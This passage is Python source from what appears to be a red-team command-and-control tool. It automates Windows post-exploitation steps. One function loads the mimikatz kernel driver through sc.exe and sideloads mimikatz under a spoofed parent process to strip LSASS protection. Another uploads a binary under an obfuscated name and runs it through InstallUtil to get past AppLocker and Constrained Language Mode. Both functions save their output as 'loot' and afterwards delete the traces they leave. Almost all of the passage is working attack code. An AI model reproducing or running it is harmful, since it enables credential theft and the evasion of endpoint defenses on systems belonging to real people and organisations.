                "Disable PPL (extension)",
                file_path=local,
                description="mimikatz PPL removal via driver extension",
                size_bytes=len(output),
            )
            display = output[:102400]
            if len(output) > 102400:
                display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
            op.log_output(display, header=ext_header)
        else:
            op.log("mimikatz executed (no output)")

        op.log("PPL removal complete — LSASS should no longer be protected")
    except Exception as e:
        op.log(f"mimikatz extension call failed: {e}", level="error")


async def _disable_ppl_manual(op, session, mimikatz_path, remote_driver, ppid, params):
    """Manual mode: create kernel service via sc.exe, then sideload mimikatz."""
    # Step 1: clean up any existing mimidrv service, then create
    try:
        await execute_long(session, "cmd.exe", ["/c", "sc stop mimidrv"], output=True, timeout=15, ppid=ppid)
    except Exception:
        pass
    try:
        await execute_long(session, "cmd.exe", ["/c", "sc delete mimidrv"], output=True, timeout=15, ppid=ppid)
    except Exception:
        pass

    def _log_exec_ppl(exe, args_str, result):
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        combined = ""
        if stdout.strip():
            combined += stdout.strip()
        if stderr.strip():
            combined += ("\n" if combined else "") + f"stderr: {stderr.strip()}"
        if combined:
            op.log_output(combined, header=fmt_execute(exe, args_str, ppid))

    sc_create_cmd = f"sc create mimidrv binPath= {remote_driver} type= kernel start= demand"
    sc_create_args = ["/c", sc_create_cmd]
    sc_create_display = f"/c {sc_create_cmd}"
    op.log(f"[*] {fmt_execute('cmd.exe', sc_create_display, ppid)}")
    try:
        result = await execute_long(session, "cmd.exe", sc_create_args, output=True, timeout=30, ppid=ppid)
        _log_exec_ppl("cmd.exe", sc_create_display, result)
    except Exception as e:
        op.log(f"sc create failed: {e}", level="error")
        return

    # Step 2: sc start mimidrv
    sc_start_args = ["/c", "sc start mimidrv"]
    sc_start_display = "/c sc start mimidrv"
    op.log(f"[*] {fmt_execute('cmd.exe', sc_start_display, ppid)}")
    try:
        result = await execute_long(session, "cmd.exe", sc_start_args, output=True, timeout=30, ppid=ppid)
        _log_exec_ppl("cmd.exe", sc_start_display, result)
    except Exception as e:
        op.log(f"sc start failed: {e}", level="error")
        return

    # Step 3: sideload mimikatz.exe with PPL removal commands
    mimikatz_data = mimikatz_path.read_bytes()
    op.log(f"Loaded mimikatz: {mimikatz_path.name} ({len(mimikatz_data)} bytes)")

    proc_cfg = parse_process_params(params)
    ppid_sideload = await resolve_ppid(session, proc_cfg["ppid"])
    mimi_args = (
        '"privilege::debug" '
        '"token::elevate" '
        '"!processprotect /process:lsass.exe /remove" '
        '"exit"'
    )
    sideload_header = fmt_sideload("mimikatz", mimi_args, ppid_sideload, proc_cfg["process"], proc_cfg["process_args"])
    op.log(f"[*] {sideload_header}")

    try:
        result = await sideload_with_params(
            session,
            data=mimikatz_data,
            process_name=proc_cfg["process"],
            arguments=mimi_args,
            ppid=ppid,
            process_args=proc_cfg["process_args"],
            timeout=120,
        )

        if result.Response and result.Response.Err:
            op.log(f"mimikatz sideload error: {result.Response.Err}", level="error")
            return

        output = result.Result if result.Result else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "disable_ppl_output.txt", output.encode("utf-8"))
            op.store_loot(
                "execution",
                "Disable PPL (manual)",
                file_path=local,
                description="mimikatz PPL removal via manual sc driver + sideload",
                size_bytes=len(output),
            )
            display = output[:102400]
            if len(output) > 102400:
                display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
            op.log_output(display, header=sideload_header)
        else:
            op.log("mimikatz sideload executed (no output)")

        op.log("PPL removal complete — LSASS should no longer be protected")
    except Exception as e:
        op.log(f"mimikatz sideload failed: {e}", level="error")
    finally:
        # Clean up: stop and delete the driver service
        try:
            op.log("[*] Cleaning up mimidrv service")
            await execute_long(session, "cmd.exe", ["/c", "sc stop mimidrv"], output=True, timeout=15, ppid=ppid)
            await execute_long(session, "cmd.exe", ["/c", "sc delete mimidrv"], output=True, timeout=15, ppid=ppid)
        except Exception:
            op.log("Could not clean up mimidrv service", level="debug")


async def run_installutil_bypass(op_id: str, session_id: str, params: dict):
    """AppLocker/CLM bypass via InstallUtil.

    Uploads a .NET binary to C:\\Windows\\Tasks with an obfuscated name,
    then executes it through InstallUtil's /U (uninstall) mode which
    bypasses Constrained Language Mode and AppLocker.

    Parameters (from action template):
        filepath: Local path to the .NET binary (.exe)
    """
    import secrets

    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    filepath = params.get("filepath", "").strip()

    if not filepath:
        op.log("No binary path provided", level="error")
        return

    local_path = Path(filepath)
    if not local_path.exists():
        op.log(f"File not found: {local_path}", level="error")
        return

    # Generate obfuscated remote filename
    obf_name = secrets.token_hex(4) + ".exe"
    remote_path = f"C:\\Windows\\Tasks\\{obf_name}"

    # Upload the binary
    file_data = local_path.read_bytes()
    op.log(f"Loaded {local_path.name} ({len(file_data):,} bytes)")
    op.log(f"[*] upload -- {local_path.name} -> {remote_path}")

    try:
        await upload_overwrite(session, remote_path, file_data)
    except Exception as e:
        op.log(f"Upload failed: {e}", level="error")
        return

    # Build InstallUtil command
    installutil = r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe"
    args_str = f"/logfile= /LogToConsole=false /U {remote_path}"
    args = ["/logfile=", "/LogToConsole=false", "/U", remote_path]

    exec_cfg = parse_execute_params(params)
    ppid = await resolve_ppid(session, exec_cfg["ppid"])

    exec_header = fmt_execute(installutil, args_str, ppid)
    op.log(f"[*] {exec_header}")

    try:
        result = await execute_long(
            session,
            installutil,
            args,
            output=True,
            timeout=600,
            ppid=ppid,
        )

        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""

        combined = ""
        if stdout.strip():
            local_file = save_loot_file(op.op_id, op.session_id, "installutil_output.txt", stdout.encode())
            op.store_loot(
                "execution",
                "InstallUtil Bypass Output",
                file_path=local_file,
                description=f"AppLocker/CLM bypass via InstallUtil /U",
                size_bytes=len(stdout),
            )
            combined = stdout[:102400]
            if len(stdout) > 102400:
                combined += f"\n\n[... truncated, {len(stdout):,} bytes total — see Results for full output]"
        if stderr.strip():
            combined += ("\n" if combined else "") + f"stderr: {stderr[:500]}"
        if combined:
            op.log_output(combined, header=exec_header)
        else:
            op.log("InstallUtil executed (no output)")
    except Exception as e:
        op.log(f"InstallUtil execution failed: {e}", level="error")
    finally:
        # Clean up uploaded binary
        try:
            op.log(f"[*] rm -- {remote_path}")
            rm_result = await session.rm(remote_path)
            if hasattr(rm_result, '__await__'):
                import asyncio
                await asyncio.wait_for(rm_result, timeout=30)
        except Exception:
            op.log(f"Could not clean up {remote_path}", level="debug")
